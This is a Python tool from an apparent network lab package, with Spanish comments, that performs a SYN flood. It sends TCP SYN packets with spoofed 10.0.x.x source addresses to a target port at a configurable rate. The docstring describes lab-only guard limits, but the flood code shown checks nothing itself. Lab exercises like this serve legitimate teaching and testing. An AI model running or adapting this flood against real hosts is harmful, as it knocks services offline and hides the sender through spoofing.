"""Inundación SYN para el Caso 1.

Envía SYN con direcciones de origen falsificadas del rango interno 10.0.0.0/16
(que solo existe dentro del lab) hacia un puerto del servidor. El servidor, si
hay un listener, responde SYN/ACK a la IP falsificada, que nunca completa el
handshake: la conexión queda medio abierta (SYN_RECV). Bajo ``guard``: destino
en el lab, origen en el rango de falsificación, tope de pps y presupuesto.

Uso: ``python -m netlab.tools.synflood --dst 192.168.50.20 --dport 80 --rate 1500 --count 3000``
"""
from __future__ import annotations

import argparse
import random
import sys

from ..net import build_tcp
from .sender import RawSender


def flood(dst: str, dport: int, rate: float, count: int, seed: int = 1) -> int:
    rng = random.Random(seed)
    duration = max(1.0, count / rate + 2.0)
    with RawSender(pps=rate, duration_s=duration) as tx:
        for _ in range(count):
            src = f"10.0.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
            sport = rng.randint(1024, 65000)
            pkt = build_tcp(src, dst, sport, dport, seq=rng.getrandbits(32), flags=0x02, win=8192)
            tx.send(pkt, src, dst)
    return count


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="netlab.tools.synflood")
    ap.add_argument("--dst", default="192.168.50.20")
    ap.add_argument("--dport", type=int, default=80)
    ap.add_argument("--rate", type=float, default=1500.0)
    ap.add_argument("--count", type=int, default=3000)
    ap.add_argument("--seed", type=int, default=1)
    args = ap.parse_args(argv)
    n = flood(args.dst, args.dport, args.rate, args.count, args.seed)
    print(f"[synflood] {n} SYN falsificados -> {args.dst}:{args.dport}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
